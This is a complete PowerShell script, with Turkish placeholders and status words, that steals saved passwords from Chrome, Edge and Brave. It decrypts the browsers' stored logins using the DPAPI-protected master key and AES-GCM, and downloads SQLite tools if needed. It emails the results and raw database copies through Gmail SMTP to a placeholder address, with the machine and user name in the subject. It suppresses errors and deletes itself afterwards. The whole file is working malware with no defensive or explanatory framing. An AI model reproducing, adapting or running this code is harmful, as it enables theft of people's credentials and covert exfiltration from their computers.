$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
$smtpHost='smtp.gmail.com'
$smtpPort=587
$smtpUser='SENIN@gmail.com'
$smtpPass='UYGULAMA_SIFRESI'
$mailTo='SENIN@gmail.com'

Add-Type -TypeDefinition @'
using System;
using System.Text;
using System.Runtime.InteropServices;

public static class C {
  [StructLayout(LayoutKind.Sequential)] public struct BLOB { public int cbData; public IntPtr pbData; }
  [DllImport("crypt32.dll", SetLastError=true)] public static extern bool CryptUnprotectData(ref BLOB i, IntPtr d, IntPtr e, IntPtr r, IntPtr p, int f, ref BLOB o);

  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] public static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string a, string i, int f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] public static extern int BCryptSetProperty(IntPtr h, string p, byte[] v, int n, int f);
  [DllImport("bcrypt.dll")] public static extern int BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr o, int n, byte[] s, int sn);
  [DllImport("bcrypt.dll")] public static extern int BCryptDecrypt(IntPtr k, byte[] i, int il, IntPtr pad, byte[] iv, int ivl, byte[] o, int ol, out int r, int f);
  [DllImport("bcrypt.dll")] public static extern int BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll")] public static extern int BCryptCloseAlgorithmProvider(IntPtr h, int f);

  [StructLayout(LayoutKind.Sequential)]
  public struct AI {
    public int cbSize; public int dwInfoVersion;
    public IntPtr pbNonce; public int cbNonce;
    public IntPtr pbAuthData; public int cbAuthData;
    public IntPtr pbTag; public int cbTag;
    public IntPtr pbMacContext; public int cbMacContext;
    public int cbAAD; public long cbData; public int dwFlags;
  }

  public static byte[] Dpapi(byte[] d) {
    BLOB i = new BLOB(); BLOB o = new BLOB();
    i.cbData = d.Length; i.pbData = Marshal.AllocHGlobal(d.Length);
    Marshal.Copy(d, 0, i.pbData, d.Length);
    if (!CryptUnprotectData(ref i, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, ref o)) return null;
    byte[] r = new byte[o.cbData];
    Marshal.Copy(o.pbData, r, 0, o.cbData);
    return r;
  }

  public static byte[] Gcm(byte[] key, byte[] nonce, byte[] tag, byte[] ct) {
    IntPtr h, k;
    if (BCryptOpenAlgorithmProvider(out h, "AES", null, 0) != 0) return null;
    byte[] m = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
    BCryptSetProperty(h, "ChainingMode", m, m.Length, 0);
    if (BCryptGenerateSymmetricKey(h, out k, IntPtr.Zero, 0, key, key.Length) != 0) { BCryptCloseAlgorithmProvider(h, 0); return null; }
    AI a = new AI();
    a.cbSize = Marshal.SizeOf(typeof(AI)); a.dwInfoVersion = 1;
    a.pbNonce = Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce, 0, a.pbNonce, nonce.Length); a.cbNonce = nonce.Length;
    a.pbTag = Marshal.AllocHGlobal(tag.Length); Marshal.Copy(tag, 0, a.pbTag, tag.Length); a.cbTag = tag.Length;
    IntPtr pi = Marshal.AllocHGlobal(a.cbSize); Marshal.StructureToPtr(a, pi, false);
    byte[] o = new byte[ct.Length]; int r = 0;
    int st = BCryptDecrypt(k, ct, ct.Length, pi, null, 0, o, o.Length, out r, 0);
    BCryptDestroyKey(k); BCryptCloseAlgorithmProvider(h, 0);
    if (st != 0) return null;
    byte[] res = new byte[r]; Array.Copy(o, res, r);
    return res;
  }

  [DllImport("winsqlite3.dll")] public static extern int sqlite3_open_v2(byte[] f, out IntPtr db, int fl, IntPtr vfs);
  [DllImport("winsqlite3.dll")] public static extern int sqlite3_prepare_v2(IntPtr db, byte[] s, int n, out IntPtr st, IntPtr t);
  [DllImport("winsqlite3.dll")] public static extern int sqlite3_step(IntPtr st);
  [DllImport("winsqlite3.dll")] public static extern IntPtr sqlite3_column_blob(IntPtr st, int c);
  [DllImport("winsqlite3.dll")] public static extern int sqlite3_column_bytes(IntPtr st, int c);
  [DllImport("winsqlite3.dll")] public static extern int sqlite3_finalize(IntPtr st);
  [DllImport("winsqlite3.dll")] public static extern int sqlite3_close(IntPtr db);

  static byte[] Col(IntPtr st, int c) {
    IntPtr p = sqlite3_column_blob(st, c);
    int n = sqlite3_column_bytes(st, c);
    if (p == IntPtr.Zero || n <= 0) return new byte[0];
    byte[] b = new byte[n]; Marshal.Copy(p, b, 0, n);
    return b;
  }

  public static string[] Rows(string path, string sql) {
    byte[] pb = Encoding.UTF8.GetBytes(path + "\0");
    IntPtr db;
    if (sqlite3_open_v2(pb, out db, 1, IntPtr.Zero) != 0) return null;
    byte[] sb = Encoding.UTF8.GetBytes(sql + "\0");
    IntPtr st;
    if (sqlite3_prepare_v2(db, sb, -1, out st, IntPtr.Zero) != 0) { sqlite3_close(db); return null; }
    System.Collections.Generic.List<string> l = new System.Collections.Generic.List<string>();
    while (sqlite3_step(st) == 100) {
      l.Add(Encoding.UTF8.GetString(Col(st,0)) + "\u0001" + Encoding.UTF8.GetString(Col(st,1)) + "\u0001" + Convert.ToBase64String(Col(st,2)));
    }
    sqlite3_finalize(st); sqlite3_close(db);
    return l.ToArray();
  }
}
'@

$tmp=Join-Path $env:TEMP ('w'+[guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
$csv=Join-Path $tmp 'p.csv'
$lines=New-Object System.Collections.ArrayList
$raws=New-Object System.Collections.ArrayList
$bad=$false
$exe=$null

function Esc($s){ if($null -eq $s){return '""'}; return '"'+([string]$s -replace '"','""')+'"' }

function Dec($b,$k){
  if($null -eq $k){return $null}
  if($b.Length -lt 32){return $null}
  $pfx=[Text.Encoding]::ASCII.GetString($b,0,3)
  if($pfx -ne 'v10' -and $pfx -ne 'v11'){return $null}
  $n=New-Object byte[] 12; [Array]::Copy($b,3,$n,0,12)
  $cl=$b.Length-31
  $c=New-Object byte[] $cl; [Array]::Copy($b,15,$c,0,$cl)
  $t=New-Object byte[] 16; [Array]::Copy($b,$b.Length-16,$t,0,16)
  return [C]::Gcm($k,$n,$t,$c)
}

function EnsureExe(){
  if($script:exe){return $true}
  $z=Join-Path $tmp 's.zip'
  try{ Invoke-WebRequest -UseBasicParsing 'https://www.sqlite.org/2024/sqlite-tools-win-x64-3460100.zip' -OutFile $z }catch{return $false}
  Expand-Archive -LiteralPath $z -DestinationPath (Join-Path $tmp 's') -Force
  $e=Get-ChildItem -LiteralPath (Join-Path $tmp 's') -Recurse -Filter sqlite3.exe | Select-Object -First 1
  if(-not $e){return $false}
  $script:exe=$e.FullName
  return $true
}

function GetRows($db){
  try{
    $r=[C]::Rows($db,'SELECT origin_url,username_value,password_value FROM logins')
    if($null -ne $r){return $r}
  }catch{}
  if(-not (EnsureExe)){return $null}
  $o=& $script:exe -separator "`t" $db 'SELECT origin_url,username_value,hex(password_value) FROM logins' 2>$null
  $res=New-Object System.Collections.ArrayList
  foreach($l in $o){
    $p=[string]$l -split "`t"
    if($p.Count -lt 3){continue}
    $h=$p[2]
    $b=New-Object byte[] ([int]($h.Length/2))
    for($i=0;$i -lt $h.Length;$i+=2){ $b[$i/2]=[Convert]::ToByte($h.Substring($i,2),16) }
    [void]$res.Add($p[0]+[char]1+$p[1]+[char]1+[Convert]::ToBase64String($b))
  }
  return $res.ToArray()
}

$bases=@(
  "$env:LOCALAPPDATA\Google\Chrome\User Data",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
  "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
)

foreach($b in $bases){
  if(-not (Test-Path -LiteralPath $b)){continue}
  $ls=Join-Path $b 'Local State'
  if(-not (Test-Path -LiteralPath $ls)){continue}

  $k=$null
  try{
    $j=Get-Content -LiteralPath $ls -Raw | ConvertFrom-Json
    $ek=$j.os_crypt.encrypted_key
    if($ek){
      $eb=[Convert]::FromBase64String($ek)
      $eb=$eb[5..($eb.Length-1)]
      $k=[C]::Dpapi($eb)
    }
  }catch{}
  if($null -eq $k){$bad=$true}

  $lsc=Join-Path $tmp ([guid]::NewGuid().ToString('N')+'.ls')
  Copy-Item -LiteralPath $ls -Destination $lsc -Force
  [void]$raws.Add($lsc)

  $profs=Get-ChildItem -LiteralPath $b -Directory | Where-Object { $_.Name -eq 'Default' -or $_.Name -like 'Profile*' }
  foreach($pr in $profs){
    $src=Join-Path $pr.FullName 'Login Data'
    if(-not (Test-Path -LiteralPath $src)){continue}
    $cp=Join-Path $tmp ([guid]::NewGuid().ToString('N')+'.db')
    Copy-Item -LiteralPath $src -Destination $cp -Force
    [void]$raws.Add($cp)

    $rows=GetRows $cp
    if($null -eq $rows){
      [void]$lines.Add((Esc $pr.Name)+';"";"";"";kilitli')
      continue
    }
    foreach($r in @($rows)){
      $f=([string]$r).Split([char]1)
      $blob=[Convert]::FromBase64String($f[2])
      $d=Dec $blob $k
      if($null -ne $d){
        $pw=[Text.Encoding]::UTF8.GetString($d)
        if($pw.Length -eq 0){ $st='bos' } else { $st='ok' }
      } else {
        $st='cozulemedi'; $pw=[Convert]::ToBase64String($blob); $bad=$true
      }
      [void]$lines.Add((Esc $pr.Name)+';'+(Esc $f[0])+';'+(Esc $f[1])+';'+(Esc $pw)+';'+$st)
    }
  }
}

$all=@('profil;origin_url;username_value;password_value;status')+$lines.ToArray()
[IO.File]::WriteAllLines($csv,$all,(New-Object Text.UTF8Encoding($true)))

$msg=New-Object Net.Mail.MailMessage
$msg.From=New-Object Net.Mail.MailAddress($smtpUser)
$msg.To.Add($mailTo)
$msg.Subject="$env:COMPUTERNAME\$env:USERNAME"
$msg.Body="satir=$($lines.Count) bozuk=$bad"
$msg.Attachments.Add((New-Object Net.Mail.Attachment($csv)))
if($bad){ foreach($x in $raws){ $msg.Attachments.Add((New-Object Net.Mail.Attachment($x))) } }

$sc=New-Object Net.Mail.SmtpClient($smtpHost,$smtpPort)
$sc.EnableSsl=$true
$sc.Timeout=15000
$sc.Credentials=New-Object Net.NetworkCredential($smtpUser,$smtpPass)
try{ $sc.Send($msg) }catch{ [IO.File]::AppendAllText((Join-Path $tmp 'e.txt'),$_.Exception.Message) }
$msg.Dispose()
$sc.Dispose()

Remove-Item -LiteralPath $tmp -Recurse -Force
if($PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath)){ Remove-Item -LiteralPath $PSCommandPath -Force }
